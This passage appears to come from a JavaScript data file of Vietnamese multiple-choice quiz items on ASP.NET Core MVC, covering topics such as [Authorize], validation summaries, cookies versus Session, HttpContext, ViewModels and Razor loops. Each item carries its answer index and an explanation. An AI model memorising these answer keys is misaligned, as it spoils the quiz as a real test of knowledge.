      '- Nếu **KHÔNG** truyền tham số thứ 3 (`fileDownloadName`): trình duyệt mở xem trực tiếp trên tab (`Content-Disposition: inline`).',
      '- Nếu **CÓ** truyền tham số thứ 3 `"BaoCao.pdf"`: MVC gắn `Content-Disposition: attachment; filename="BaoCao.pdf"` kích hoạt tải tệp về máy!',
      '✅ Giải thích đáp án đúng: Xuất file PDF, Excel (`.xlsx`), CSV hay ZIP từ Controller luôn dùng **`return File(bytesOrStream, contentType, fileName)`**.',
      '⚠️ Mẹo MIME Type hay gặp: PDF là `"application/pdf"`, CSV là `"text/csv"`, Excel `.xlsx` là `"application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"`.'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1075,
    questionText: 'Trong ASP.NET MVC, thuộc tính Bộ lọc xác thực nào được đặt phía trên một Controller hoặc một Action Method để bắt buộc người dùng PHẢI ĐĂNG NHẬP hợp lệ thì mới được phép truy cập (nếu chưa đăng nhập sẽ tự động bị chặn/chuyển hướng về trang Login)?',
    options: [
      'Thuộc tính **`[Authorize]`** (hoặc `[Authorize(Roles = "Admin")]`).',
      'Thuộc tính `[AllowAnonymous]` (mở quyền cho khách chưa đăng nhập).',
      'Thuộc tính `[Required]` (kiểm tra trường dữ liệu không rỗng trên Model).',
      'Thuộc tính `[Serializable]` (đánh dấu lớp cho phép tuần tự hóa nhị phân).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: **`[Authorize]`** (`Microsoft.AspNetCore.Authorization.AuthorizeAttribute`) là bộ lọc bảo vệ truy cập nền tảng của ASP.NET MVC:',
      '- `[Authorize]` không tham số: chỉ cần đã đăng nhập (`User.Identity.IsAuthenticated == true`).',
      '- `[Authorize(Roles = "Admin,Teacher")]`: phải đăng nhập VÀ thuộc vai trò `Admin` HOẶC `Teacher`.',
      '✅ Giải thích đáp án đúng: Yêu cầu đăng nhập trước khi vào Action/Controller dùng **`[Authorize]`**.',
      '⚠️ Bẫy phân quyền `OR` vs `AND`: Viết chung 1 dòng `[Authorize(Roles = "Admin,Teacher")]` là phép **`OR`** (1 trong 2 quyền là vào được); còn đặt 2 dòng `[Authorize(Roles = "Admin")]` và `[Authorize(Roles = "Teacher")]` chồng nhau là phép **`AND`** (phải có đồng thời cả 2 quyền)!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1070,
    questionText: 'Trên biểu mẫu Razor View của ASP.NET Core MVC, ngoài việc hiển thị lỗi riêng lẻ cạnh từng ô nhập bằng `<span asp-validation-for="Prop"></span>`, Tag Helper nào đặt trên thẻ `<div>` ở đầu biểu mẫu dùng để hiển thị danh sách **tổng hợp các lỗi xác thực** (bao gồm cả các lỗi cấp mô hình không gắn với trường cụ thể như `"Tài khoản hoặc mật khẩu không đúng"`)?',
    options: [
      '`<div asp-validation-summary="ModelOnly" class="text-danger"></div>`.',
      '`<div asp-controller-summary="ErrorList" class="text-danger"></div>`.',
      '`<div asp-route-validation="AllErrors" class="text-danger"></div>`.',
      '`<div asp-action-validate="SummaryOnly" class="text-danger"></div>`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Phân biệt 2 chế độ cực hữu ích của **`asp-validation-summary`** (`ValidationSummary` enum):',
      '- **`ModelOnly`**: chỉ hiển thị ở khung đầu form những lỗi chung cấp toàn form (`ModelState.AddModelError("", "Sai tài khoản hoặc mật khẩu!");`), còn lỗi riêng từng ô nhường cho `<span asp-validation-for="...">` hiển thị!',
      '- **`All`**: gom liệt kê tất cả cả lỗi chung lẫn lỗi từng ô lên đầu form.',
      '✅ Giải thích đáp án đúng: Hiển thị khung tóm tắt lỗi xác thực trên form dùng **`asp-validation-summary`** (tương đương HTML Helper `@Html.ValidationSummary(...)`).',
      '⚠️ Bẫy thường gặp: Nếu đặt `asp-validation-summary="None"` thì thẻ `<div>` sẽ tắt không hiển thị bất kỳ lỗi tổng hợp nào!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1065,
    questionText: 'Khi lưu trữ dữ liệu trạng thái nhỏ (như lựa chọn giao diện Sáng/Tối `theme=dark` hoặc mã phiên) bằng **HTTP Cookies** trong ứng dụng Web ASP.NET MVC so với lưu trong **`Session`**, điểm khác biệt cơ bản về nơi lưu trữ vật lý là gì?',
    options: [
      '**Cookies** lưu trực tiếp trên **trình duyệt phía máy khách** (~4KB) gửi kèm mỗi Request, còn dữ liệu **`Session`** lưu ở **phía máy chủ** (trình duyệt chỉ giữ mã `SessionId`).',
      '**Cookies** chỉ được lưu bên trong ổ cứng của máy chủ SQL Server, còn **`Session`** lưu hoàn toàn trên thanh địa chỉ URL công khai của trình duyệt.',
      '**Cookies** có dung lượng lưu trữ không giới hạn lên tới 10 GB cho mỗi trang web để lưu trữ toàn bộ các tệp tin video bài giảng chất lượng cao.',
      'Người dùng ở phía trình duyệt hoàn toàn không có cách nào xóa hay chỉnh sửa một Cookie thông thường nếu không có mật khẩu quản trị của máy chủ.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (So sánh **Cookie** vs **Session** trong lập trình Web .NET):',
      '- **Cookie (Client-side)**: nằm trên máy người dùng (`Response.Cookies.Append(...)` / `Request.Cookies[...]`), dung lượng nhỏ ~**4 KB**.',
      '- **Session (Server-side)**: dữ liệu thật nằm trên RAM/Redis của Server, hết hạn sau thời gian không hoạt động (`IdleTimeout`, thường 20–30 phút).',
      '✅ Giải thích đáp án đúng: Cookie lưu ở **Client Browser**, còn dữ liệu Session lưu ở **Server**.',
      '⚠️ Bảo mật Cookie bắt buộc nhớ: Không lưu thông tin nhạy cảm dạng rõ trong Cookie và luôn bật `HttpOnly = true`, `Secure = true`, `SameSite = Lax/Strict` cho Cookie xác thực!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1060,
    questionText: 'Trong một Action của ASP.NET Core MVC Controller, đối tượng ngữ cảnh trung tâm nào được kế thừa sẵn qua thuộc tính `this.HttpContext` cho phép lập trình viên truy cập toàn diện vào thông tin yêu cầu (`Request`), phản hồi (`Response`), danh tính người dùng đang đăng nhập (`User`), phiên làm việc (`Session`) và địa chỉ IP kết nối (`Connection`)?',
    options: [
      'Đối tượng **`HttpContext`**.',
      'Đối tượng `DbContext` (ngữ cảnh cơ sở dữ liệu của Entity Framework, không chứa thông tin HTTP Headers hay Cookies).',
      'Đối tượng `GraphicsContext` (ngữ cảnh vẽ đồ họa 2D).',
      'Đối tượng `AppDomain` (miền thực thi tiến trình của CLR).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Mỗi khi máy chủ Web nhận một yêu cầu HTTP mới, ASP.NET Core gói toàn bộ thông tin của vòng đời yêu cầu đó vào đối tượng **`HttpContext`**:',
      '- `HttpContext.Request`: đọc `Headers`, `Cookies`, `Query`, `Form`, `Method`, `Path`.',
      '- `HttpContext.Response`: ghi `StatusCode`, `Headers`, `Cookies`.',
      '- `HttpContext.User` (`ClaimsPrincipal`): đọc thông tin người dùng đã đăng nhập (`User.Identity.Name`, `User.IsInRole("Admin")`, `User.FindFirstValue(ClaimTypes.NameIdentifier)`).',
      '- `HttpContext.Session`: đọc/ghi Session.',
      '✅ Giải thích đáp án đúng: Ngữ cảnh bao trùm mọi thông tin HTTP trong một request là **`HttpContext`** (trên `ControllerBase` còn có các thuộc tính tắt trỏ thẳng vào nó là `this.Request`, `this.Response`, `this.User`).',
      '⚠️ Lưu ý khi cần truy cập `HttpContext` bên ngoài Controller (ví dụ trong lớp Service): Đăng ký `builder.Services.AddHttpContextAccessor();` và tiêm giao diện `IHttpContextAccessor`!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1055,
    questionText: 'Khái niệm **ViewModel** (hoặc DTO giao diện, ví dụ `CreateCourseViewModel`, `LoginViewModel`) rất phổ biến trong các dự án ASP.NET MVC được định nghĩa chính xác là gì?',
    options: [
      'Lớp C# thiết kế vừa khít cho nhu cầu hiển thị và nhập liệu của một màn hình View cụ thể (gộp dữ liệu nhiều bảng, Validation UI riêng và ẩn các cột nhạy cảm).',
      'Một bảng vật lý bắt buộc phải được tạo dưới SQL Server bằng lệnh `Add-Migration` cho mỗi màn hình giao diện trên trang web của doanh nghiệp.',
      'Một tập tin kịch bản JavaScript chạy trực tiếp trên trình duyệt phía khách hàng nhằm thay thế hoàn toàn cho tệp giao diện Razor `.cshtml`.',
      'Tên gọi khác của lớp ngữ cảnh cơ sở dữ liệu `DbContext` nằm bên trong thư viện ánh xạ quan hệ đối tượng Entity Framework Core.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Tại sao mọi dự án ASP.NET MVC + EF Code First chuyên nghiệp đều tách riêng **Entity** (trong `Models/Entities`) và **ViewModel** (trong `ViewModels`)?',
      '1. **Gom dữ liệu đa bảng**: Màn hình Chi tiết Khóa học cần cả thông tin `Course`, danh sách `Lessons` và `SelectList` Giảng viên trong đúng 1 đối tượng `@model`!',
      '2. **Validation riêng theo từng màn hình**: Form Đăng ký cần thêm `ConfirmPassword` (cột không tồn tại dưới DB!).',
      '3. **Bảo mật chống Over-Posting**: Ngăn người dùng sửa lén các cột `Role`, `CreatedAt`, `PasswordHash` của Entity thật!',
      '✅ Giải thích đáp án đúng: `ViewModel` là lớp C# phục vụ riêng cho tầng View/Controller, hoàn toàn KHÔNG khai báo làm bảng `DbSet` trong `DbContext`!',
      '⚠️ Mẹo thực tế: Trong dự án lớn, người ta thường dùng thư viện `AutoMapper` / `Mapster` (hoặc viết hàm mở rộng `.ToViewModel()`) để ánh xạ nhanh giữa Entity và ViewModel.'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1050,
    questionText: 'Trong Razor View `.cshtml`, để viết một vòng lặp duyệt qua danh sách sinh viên `@model IEnumerable<Student>` và xuất mỗi sinh viên thành một dòng `<tr>` trong bảng HTML `<table>`, cú pháp Razor nào dưới đây là ĐÚNG?',
    options: [
      '`@foreach (var sv in Model) { <tr><td>@sv.StudentCode</td><td>@sv.FullName</td></tr> }`',
      '`foreach (var sv in @model) { <tr><td>sv.StudentCode</td><td>sv.FullName</td></tr> }`',
      '`@loop (Model as sv) { <tr><td>@sv.StudentCode</td><td>@sv.FullName</td></tr> }`',
      '`@while (Student sv in Model) { <tr><td>@sv.StudentCode</td><td>@sv.FullName</td></tr> }`'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc chuyển ngữ cảnh tự động cực thông minh của Razor bên trong khối `@foreach (...) { ... }` hoặc `@if (...) { ... }`:',
      '- Bắt đầu vòng lặp bằng **`@foreach (var sv in Model)`** (chú ý chữ **`Model` viết hoa chữ `M`**, và bên trong ngoặc tròn của `@foreach` đã là vùng code C# sẵn nên không viết `@Model` dư dấu `@` nữa!).',
      '- Bên trong `{ ... }`, ngay khi Razor gặp một thẻ mở HTML như **`<tr>`**, nó tự động chuyển về ngữ cảnh HTML; bên trong thẻ `<td>`, muốn in giá trị biến C# bạn đặt dấu **`@`** trước biểu thức: **`<td>@sv.FullName</td>`**!',
      '✅ Giải thích đáp án đúng: `@foreach (var sv in Model) { <tr><td>@sv.StudentCode</td><td>@sv.FullName</td></tr> }` là đoạn mã kinh điển trên mọi trang danh sách MVC.',
      '⚠️ Bẫy cú pháp: Viết `in @model` (chữ `m` thường) hoặc quên dấu `@` trước `sv.FullName` bên trong `<td>` đều là lỗi rất hay gặp khi mới viết Razor!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1045,
    questionText: 'Trong ASP.NET Core MVC, lệnh cuối cùng `app.Run();` ở cuối tệp `Program.cs` có nhiệm vụ gì?',
    options: [
      'Khởi chạy ứng dụng Web và cho máy chủ HTTP tích hợp (**Kestrel**) bắt đầu lắng nghe, xử lý các HTTP Requests.',
      'Chạy lệnh `Update-Database` xóa sạch và tạo lại toàn bộ cơ sở dữ liệu SQL Server ở mỗi lần khởi động trang web.',
      'Mở một cửa sổ giao diện Desktop Windows Forms `Form1` trực tiếp trên màn hình của máy chủ chạy hệ điều hành Linux.',
      'Chỉ biên dịch kiểm tra cú pháp của các tệp giao diện `.cshtml` rồi đóng tiến trình máy chủ ngay lập tức.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Cấu trúc 4 bước mạch lạc của tệp `Program.cs` trong mọi dự án **ASP.NET Core MVC** hiện đại:',
      '1. `var builder = WebApplication.CreateBuilder(args);` (nạp cấu hình `appsettings.json`, logging, DI builder).',
      '2. `builder.Services.Add...` (đăng ký DI: `AddControllersWithViews()`, `AddDbContext<AppDbContext>(...)`, `AddScoped<...>()`).',
      '3. `var app = builder.Build();` và cấu hình **Middleware Pipeline**.',
      '4. **`app.Run();`**: chính thức kích hoạt Web Host / **Kestrel Web Server** lắng nghe cổng mạng phục vụ người dùng cho tới khi nhận tín hiệu tắt server!',
      '✅ Giải thích đáp án đúng: `app.Run();` khởi chạy máy chủ Web lắng nghe các HTTP Requests.',
      '⚠️ Lưu ý: Mọi cấu hình `builder.Services.Add...` bắt buộc phải viết **TRƯỚC** dòng `var app = builder.Build();`, và mọi `app.Use...` / `app.Map...` phải viết **TRƯỚC** dòng `app.Run();`!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1040,
    questionText: 'Khi muốn trả về một chuỗi văn bản thuần túy (plain text, ví dụ `"OK - Server Healthy"`) trực tiếp từ một Action trong ASP.NET MVC Controller mà không cần tạo tệp giao diện `.cshtml` cũng không bọc định dạng dấu ngoặc kép JSON, phương thức trợ giúp nào trên `Controller` là gọn và đúng nhất?',
    options: [
      'Gọi **`return Content("OK - Server Healthy");`** (trả về đối tượng **`ContentResult`** ghi thẳng chuỗi `text/plain`).',
      'Gọi `return View("OK - Server Healthy");` (đi tìm tệp giao diện tên là `OK - Server Healthy.cshtml` và báo lỗi!).',
      'Gọi `return PartialView("OK - Server Healthy");` (cũng đi tìm tệp Partial View `.cshtml` và báo lỗi không thấy!).',
      'Gọi `return NotFound("OK - Server Healthy");` (trả về mã báo lỗi HTTP 404 Not Found thay vì mã HTTP 200 OK!).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Phương thức **`Content(string content, string contentType)`** tạo ra một **`ContentResult`** ghi thẳng chuỗi văn bản vào thân HTTP Response với mã HTTP 200 OK mà không đi qua Razor View Engine.',
      '✅ Giải thích đáp án đúng: Rất tiện lợi cho các endpoint kiểm tra sức khỏe hệ thống (`/health`), webhook xác thực domain hoặc trả nội dung văn bản/XML/HTML động tùy chỉnh.',
      '⚠️ Bẫy cực hay gặp: Viết `return View("Xin chào");` vì tưởng `View(...)` sẽ in chữ `"Xin chào"` ra màn hình — thực tế `View("Xin chào")` hiểu chuỗi đó là **tên tệp `.cshtml` cần tìm** nên lập tức ném lỗi không tìm thấy `Views/Home/Xin chào.cshtml`! Muốn in thẳng chuỗi văn bản phải dùng **`return Content("Xin chào");`**!'
    ].join('\n')
  }
];
